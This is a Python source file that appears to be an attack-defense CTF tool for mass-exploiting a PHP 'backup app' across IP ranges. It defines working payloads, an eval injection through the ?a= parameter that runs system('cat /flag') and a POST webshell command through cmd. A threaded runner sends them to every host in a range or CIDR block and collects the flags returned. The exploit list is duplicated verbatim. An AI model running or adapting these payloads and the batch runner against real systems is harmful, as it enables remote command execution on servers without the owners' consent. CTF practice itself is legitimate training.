import re
import requests
import concurrent.futures
from dataclasses import dataclass, field
from typing import List, Optional, Callable

FLAG_PATTERN = re.compile(r'flag\{[^}]+\}', re.IGNORECASE)

DEFAULT_FLAG_PATH = '/flag'

# Known exploit payloads for the backup PHP app
# function.php: eval('$obj->'.$action.'();') with no real sanitization
# NOTE: 'cmd' is a lambda that takes flag_path and returns the command string
EXPLOITS = [
    {
        'name': 'eval-injection via ?a= (backup app)',
        'method': 'GET',
        'path': '/index.php',
        'params': lambda cmd: {'c': 'User', 'a': f'Index);{cmd};//'},
        'cmd': lambda fp: f"system('cat {fp} 2>/dev/null');",
    },
    {
        'name': 'POST webshell (?cmd=)',
        'method': 'POST',
        'path': '/',
        'params': lambda cmd: {},
        'post': lambda cmd: {'cmd': cmd},
        'cmd': lambda fp: f'cat {fp} 2>/dev/null',
    },
]

EXPLOITS2 = [
    {
        'name': 'eval-injection via ?a= (backup app)',
        'method': 'GET',
        'path': '/index.php',
        'params': lambda cmd: {'c': 'User', 'a': f'Index);{cmd};//'},
        'cmd': lambda fp: f"system('cat {fp} 2>/dev/null');",
    },
    {
        'name': 'POST webshell (?cmd=)',
        'method': 'POST',
        'path': '/',
        'params': lambda cmd: {},
        'post': lambda cmd: {'cmd': cmd},
        'cmd': lambda fp: f'cat {fp} 2>/dev/null',
    },
]


@dataclass
class AttackResult:
    ip: str
    port: int
    success: bool
    flags: List[str] = field(default_factory=list)
    raw: str = ''
    error: str = ''


def _try_exploit(ip, port, exploit, flag_path, timeout=8) -> Optional[str]:
    base = f"http://{ip}:{port}"
    cmd = exploit['cmd'](flag_path)
    try:
        if exploit['method'] == 'GET':
            params = exploit['params'](cmd)
            r = requests.get(base + exploit['path'], params=params, timeout=timeout)
        else:
            post_data = exploit.get('post', lambda c: {})(cmd)
            r = requests.post(base + exploit['path'], data=post_data, timeout=timeout)
        return r.text
    except Exception:
        return None


def attack_single(ip: str, port: int, custom_path: str = '', custom_param: str = '',
                  flag_path: str = DEFAULT_FLAG_PATH, timeout: int = 8) -> AttackResult:
    result = AttackResult(ip=ip, port=port, success=False)

    # Try built-in exploits
    for exploit in EXPLOITS:
        text = _try_exploit(ip, port, exploit, flag_path, timeout)
        if text is None:
            continue
        flags = FLAG_PATTERN.findall(text)
        if flags:
            result.success = True
            result.flags = list(set(flags))
            result.raw = text[:500]
            return result

    # Try custom webshell path if provided
    if custom_path:
        try:
            url = f"http://{ip}:{port}{custom_path}"
            params = {custom_param: f'cat {flag_path} 2>/dev/null'} if custom_param else {}
            r = requests.get(url, params=params, timeout=timeout)
            flags = FLAG_PATTERN.findall(r.text)
            if flags:
                result.success = True
                result.flags = list(set(flags))
                result.raw = r.text[:500]
                return result
        except Exception as e:
            result.error = str(e)

    return result


def batch_attack(
    ips: List[str],
    port: int,
    custom_path: str = '',
    custom_param: str = '',
    flag_path: str = DEFAULT_FLAG_PATH,
    timeout: int = 8,
    max_workers: int = 20,
    progress_fn: Optional[Callable] = None,
) -> List[AttackResult]:
    results = []

    def _attack(ip):
        r = attack_single(ip, port, custom_path, custom_param, flag_path, timeout)
        if progress_fn:
            progress_fn(r)
        return r

    with concurrent.futures.ThreadPoolExecutor(max_workers=max_workers) as ex:
        futures = {ex.submit(_attack, ip): ip for ip in ips}
        for f in concurrent.futures.as_completed(futures):
            try:
                results.append(f.result())
            except Exception:
                pass

    return results


def generate_ip_list(subnet: str, exclude: str = '') -> List[str]:
    """Generate IPs from various formats:
    - Range: 10.0.0.1-30
    - CIDR /24: 10.0.0.0/24
    - Single IP: 10.0.0.5
    - Comma-separated mix: 10.0.0.1-10,10.0.1.5,10.0.2.0/24
    """
    ips = []
    exclude_set = {e.strip() for e in exclude.split(',') if e.strip()}

    # Split by comma or newline to support multiple segments
    segments = re.split(r'[,\n]+', subnet.strip())

    for seg in segments:
        seg = seg.strip()
        if not seg:
            continue

        # Range format: 10.0.0.1-30
        range_match = re.match(r'^(\d+\.\d+\.\d+\.)(\d+)-(\d+)$', seg)
        if range_match:
            prefix = range_match.group(1)
            start, end = int(range_match.group(2)), int(range_match.group(3))
            for i in range(start, end + 1):
                ip = f"{prefix}{i}"
                if ip not in exclude_set:
                    ips.append(ip)
            continue

        # CIDR format: 10.0.0.0/24 (supports any prefix length)
        cidr_match = re.match(r'^(\d+\.\d+\.\d+\.\d+)/(\d+)$', seg)
        if cidr_match:
            base_ip = cidr_match.group(1)
            mask = int(cidr_match.group(2))
            if 0 <= mask <= 32:
                parts = [int(x) for x in base_ip.split('.')]
                base_int = (parts[0] << 24) | (parts[1] << 16) | (parts[2] << 8) | parts[3]
                host_bits = 32 - mask
                network = base_int & ~((1 << host_bits) - 1)
                # skip network address (first) and broadcast (last)
                for offset in range(1, (1 << host_bits) - 1):
                    n = network + offset
                    ip = f"{(n >> 24) & 0xff}.{(n >> 16) & 0xff}.{(n >> 8) & 0xff}.{n & 0xff}"
                    if ip not in exclude_set:
                        ips.append(ip)
            continue

        # Single IP: 10.0.0.5
        single_match = re.match(r'^(\d+\.\d+\.\d+\.\d+)$', seg)
        if single_match:
            ip = single_match.group(1)
            if ip not in exclude_set:
                ips.append(ip)

    return ips
